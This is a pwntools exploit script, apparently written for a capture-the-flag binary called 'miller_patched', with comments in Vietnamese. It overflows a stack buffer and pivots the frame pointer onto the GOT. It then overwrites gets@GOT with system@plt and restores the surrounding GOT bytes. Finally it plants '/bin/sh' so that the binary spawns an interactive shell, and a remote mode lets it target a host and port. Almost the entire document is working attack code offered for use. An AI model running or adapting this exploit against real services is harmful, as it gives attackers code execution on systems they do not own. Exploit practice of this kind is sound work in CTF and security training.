from pwn import *
import sys

exe = ELF('./miller_patched', checksec=False)
context.binary = exe
context.log_level = 'debug'

def start():
    if args.REMOTE:
        return remote(sys.argv[2], int(sys.argv[3]))
    return process('./miller_patched')

io = start()

# =========================================================================
# ĐỊA CHỈ TRỌNG YẾU TỪ READELF & PWNTOOLS
# =========================================================================
gadget_addr = 0x401450   # lea rax,[rbp-0x110]; mov rdi,rax; call gets
ret_gadget  = 0x40101a   # Lệnh ret dùng để căn lề Stack 16-byte

# Nhờ bảng Relocation, Pwntools sẽ tự tính ra địa chỉ thật sự!
system_plt  = exe.plt['system'] 
gets_got    = exe.got['gets']   # Từ readelf ta biết là 0x405020

offset_to_rbp = 0x110

# =========================================================================
# BƯỚC 1: PIVOT VỀ gets_got
# =========================================================================
payload1 = b"A" * offset_to_rbp

# Ép chương trình lấy gets_got làm trung tâm
fake_rbp1 = gets_got + 0x110
payload1 += p64(fake_rbp1)
payload1 += p64(gadget_addr) # Gọi hàm gets(gets_got)

io.sendlineafter(b"What size will have you re message\n", b"100")
io.sendlineafter(b"Enter you re message\n", payload1)

# =========================================================================
# BƯỚC 2: NINJA BSS RESTORE + RCE
# =========================================================================
# Đọc chính xác 256 bytes bảng GOT gốc trên ổ cứng để đắp lại
original_padding = bytearray(exe.read(gets_got + 8, 0x110 - 8))

# Xóa các ký tự \n (0x0a) để tránh làm hàm gets ngắt sớm
for i in range(len(original_padding)):
    if original_padding[i] == 0x0a:
        original_padding[i] = 0

# Giấu chữ "/bin/sh\x00" vào vùng an toàn trong BSS
sh_offset = 0x80
sh_bytes = b"/bin/sh\x00"
idx = sh_offset - 8 
original_padding[idx : idx + len(sh_bytes)] = sh_bytes

# Ráp payload 2
payload2  = p64(system_plt)         # 0x00: gets_got bị đè chính xác thành system@plt
payload2 += bytes(original_padding) # 0x08 -> 0x110: Trả lại mọi thứ y như cũ!

# Tính toán RBP mới để rbp-0x110 trỏ thẳng vào /bin/sh
fake_rbp2 = gets_got + sh_offset + 0x110

payload2 += p64(fake_rbp2)    # pop rbp
payload2 += p64(ret_gadget)   # Căn lề Stack 16-byte
payload2 += p64(gadget_addr)  # ret nhảy về gadget -> system("/bin/sh")

sleep(0.5)
log.info("Đang gửi Payload 2 (Ninja BSS Restore)...")
io.sendline(payload2)

log.success("Đã chiếm được cờ (Flag)! Chào mừng đến với Shell.")
io.interactive()